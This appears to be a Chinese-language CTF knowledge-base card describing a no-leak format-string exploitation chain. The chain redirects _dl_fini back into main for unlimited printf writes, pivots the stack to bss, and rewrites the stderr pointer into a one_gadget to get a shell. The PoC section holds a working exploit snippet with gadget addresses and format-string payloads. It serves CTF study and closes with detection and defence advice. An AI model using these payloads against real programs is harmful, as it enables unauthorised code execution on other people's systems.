---
id: ctf-pwn-unprintable-format-string-loop-ret2main-stack-pivot-onegadget
title: 格式化字符串无限 printf 循环链：劫持 dl_fini 回调跳回 main 读入循环 → %hn 任意写 + pop rsp 栈迁移 → adc [rbp+48h],edx 把 stderr 改成 one_gadget → __libc_csu_init 调用拿 shell
type: scenario
domain: ctf
path: ctf/pwn
technique: format-string-dl-fini-ret2main-loop-pivot-adc-stderr-onegadget
tags:
- ctf
- pwn
- format-string
- ret2main
- stack-pivot
- one-gadget
- libc-csu
- no-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1288
  verified_at: '2026-12-15T05:27:15+08:00'
  notes: 已对照原文 exp 片段核对 dl_fini→ret2main 无限 printf→栈迁移→adc 改 stderr→csu 调 one_gadget 链路；未本机复现。
url: /docs/ctf/pwn/ctf-pwn-unprintable-format-string-loop-ret2main-stack-pivot-onegadget/
draft: false
kb_aliases:
- 无限 printf 循环
- 格式化字符串循环利用
- dl_fini 劫持控制流
- pop rsp 栈迁移
- adc [rbp+48h] edx
- stderr 改 one_gadget
- __libc_csu_init got
---

## 一句话结论

题目没有直接给 libc 泄漏、只有一个 printf 格式化字符串时，可先借退出时 `_dl_fini` 的 `call [r12+rdx*8]`（r12 来自栈上残留的 ld.so 指针 `[rbx]`）把控制流改回 main 的 `read→printf` 循环；循环后栈上第 23 个参数正好指向 printf 的返回地址，用 `%23$hn` 把它改回 `0x4007a3` 得到无限次格式化字符串机会；随后用 `%hhn/%hn` 任意写把栈返回地址写成 bss 地址并配合 `pop rsp` 完成 ROP，再用 `adc [rbp+48h],edx`（rbp/edx 可控）把 bss 里的 `stderr` 指针改成 one_gadget，最后用 `__libc_csu_init` 的 `call qword ptr [r12+rbx*8]` 进入 one_gadget 拿 shell。

## 原理

- **劫持控制流（dl_fini）**：程序 `exit` 时执行 `_dl_fini`：`<_dl_fini+819>: call qword ptr [r12+rdx*8]`（rdx=0）；`<_dl_fini+777>: mov r12,[rax+0x8]; mov rax,[rbx+0x120]; add r12,[rbx]`——rbx 指向栈上残留的 ld.so 地址，通过格式化字符串改 `[rbx]` 可把 r12 从 fini_array 改成指向 bss，从而让 `call [r12]` 跳到可控地址。
- **ret2main 无限循环**：main 中 `0x4007A3: mov edx,1000h; mov esi, offset buf; mov edi,0; call read`，读入 bss 后再 printf。第一次劫持跳回 `0x4007A3`，此时栈上第 23 个参数指向 printf 的返回地址——用 `%23$hn` 将其改回 `0x4007A3`，形成“读入（含格式化串）→ printf → 回 read”的无限循环 printf。
- **任意写 + 栈迁移**：无限循环下可反复用 `%hhn/%hn` 写任意地址（`%N$hhn` 改指针低位拼接）；把 printf 返回地址后面写成 bss 地址并接 `pop rsp` gadget（0x40082d）完成栈迁移到 bss 的 ROP 链。
  - 小坑：printf 输出超过 0x2000 字节后 `%hn` 写不了值（计数/缓冲限制），需爆破到合适栈地址（高 16 位满足条件时再打；exp 里 `if stack%0x10000 > 0x2000: retry`）。
- **无泄漏构造 libc 调用**：bss 中有 `stdin/stdout/stderr` 三个 libc 指针（0x601040 等）。用 gadget `0x4006E8: adc [rbp+48h], edx`（rbp、edx 都可在 ROP 中控制）把 `stderr` 指针加上差值改成 one_gadget 地址；再用 `__libc_csu_init` 的通用调用序列 `call qword ptr [r12+rbx*8]`（把 r12 指向 stderr 槽、rbx=0）即执行 one_gadget。
- **拿 flag**：shell 后 `cat flag >&0` 重定向输出。

## 触发条件

- 64 位 ELF，存在 `printf(user_buf)` 型格式化字符串写原语（栈上可寻址到返回地址/指针）。
- 无直接 libc 泄漏；但 bss 中有指向 libc 的 `stdin/stdout/stderr` 指针。
- 栈上残留 ld.so 指针可被 dl_fini 路径利用；或程序别的可控回调可回到 main。
- 可预测/爆破栈地址低 16 位（原文由 gift 泄露的栈地址推算 `stack = gift - 0x118`，`stack%0x10000>0x2000` 就重连）。

## 利用步骤

1. 读 gift 栈地址算 `stack`，判断 `stack%0x10000 <= 0x2000` 才继续。
2. 用格式化串写（`%26$hn` 等）把 `[rbx]` 改掉，使 `_dl_fini` 的 r12 指向 bss；退出时 `call [r12]` 跳回 `0x4007A3`（main 的 read 循环）。
3. 栈上第 23 个参数指向 printf 返回地址：`%23$hn` 写 `0x4007a3` → 无限循环 printf/read。
4. 用 `write_addr`/`write_value`（`%13$hhn`、`%14$hhn`、`%18$hn`、`%23$hn` 组合）向 `stack`、`stack+…` 写：先写一个 bss 地址（如 0x601060+0x300）到 printf 返回地址，再接 `pop rsp` gadget（0x40082d）→ ROP 栈迁移到 bss。
5. ROP 在 bss 布置 `prbx=0x40082A` 等 `__libc_csu_init` 序列：设 r12 指向 stderr 槽、rbx=0；先执行 `adc [rbp+48h], edx` 把 stderr（0x601040）改成 `one_gadget`；再走 `call [r12+rbx*8]` 调 one_gadget。
6. `cat flag >&0`（或 cat flag 到 stdout）读 flag。

## PoC

```python
# 关键片段（原文 exp）
ru('This is your gift: ')
stack = int(ru('\n'), 16) - 0x118
if stack % 0x10000 > 0x2000: exit()          # 栈低位爆破门槛

# 第一次：%26$hn 改 [rbx] 让 dl_fini -> bss -> 跳回 main 读循环
se('%' + str(buf-0x600DD8) + 'c%26$hn'.ljust(0x100, '\x00') + p64(0x4007A3))

# %23$hn 把 printf 返回地址改回 0x4007a3（无限 printf）
tmp = (stack + 0x40) % 0x10000
se('%c'*16 + '%' + str(tmp-16) + 'c%hn%' + str((163-(tmp%0x100)+0x100)%0x100) + 'c%23$hhn\x00')

rop = 0x601060 + 0x200
write_value(stack, p64(rop)[:6])             # 栈上写 bss 地址（%hhn 逐字节）

prbp, prsp, adc = 0x400690, 0x40082d, 0x4006E8
arsp, prbx, call, stderr = 0x400848, 0x40082A, 0x400810, 0x601040
payload  = p64(arsp)*3
payload += flat(prbx, 0, stderr-0x48, rop, 0xFFD2BC07, 0, 0, call)
payload += flat(adc, 0, prbx, 0, 0, stderr, 0, 0, 0, 0x400819)
se(('%' + str(0x82d) + 'c%23$hn').ljust(0x200, '\0') + payload)
```

## 变体与关联

- 格式化字符串任意写基础：[[ctf-pwn-blind-format-string-dump-binary-got-hijack]]、[[ctf-pwn-format-string-stack-secret-self-compare-auth-ret2libc]]。
- ret2main / 循环菜单换无限机会的思路类似：[[ctf-pwn-got-write-granularity-exit-got-loop-ret2system]]。
- one_gadget 与 __libc_csu_init 通用调用序列（本卡无泄漏用 adc gadget 改 stderr 指针替代 leak）。
- 边界：需要栈上能找到被 %n 寻址到的目标（第 23/26 参数）；libc 版本决定 one_gadget 偏移；`%hn` 大计数限制需调整。

## 检测与防御

- 修复：printf("%s", buf) 等格式化安全写法；开启 FORTIFY；栈保护与 PIE/ASLR。
- 检测：输入中出现 `%n$hn`/`%hhn`/`%p` 系列；异常 `_dl_fini` 回调目标。
- 防御：RELRO 全开（bss 中 GOT/指针不可写部分）、CET shadow stack、libc 安全版本。
